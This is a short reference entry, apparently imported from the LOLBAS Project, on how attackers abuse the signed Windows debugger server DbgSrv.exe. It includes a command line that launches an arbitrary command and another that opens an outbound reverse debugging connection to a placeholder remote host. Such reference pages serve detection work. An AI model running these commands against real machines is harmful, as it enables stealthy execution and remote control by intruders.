---
title: "DbgSrv.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# DbgSrv.exe

A process server included with Debugging Tools for Windows for remote user-mode debugging.

## How attackers use it
- **Execute** (T1127): Creates a process server and launches the specified command using the DbgSrv.exe -c option.
  `dbgsrv.exe -t tcp:port=5005 -c {CMD}`
- **Execute** (T1127): Establishes an outbound reverse connection from the DbgSrv process server to a remote debugging client using the clicon option. A connected debugging client can subsequently interact with processes through the remote debugging session.
  `dbgsrv.exe -t tcp:clicon={HOST},port={PORT}`

## Normal locations
- `C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\dbgsrv.exe`
- `C:\Program Files (x86)\Windows Kits\10\Debuggers\x86\dbgsrv.exe`
- `C:\Program Files\Debugging Tools for Windows (x64)\dbgsrv.exe`
- `C:\Program Files\Debugging Tools for Windows (x86)\dbgsrv.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
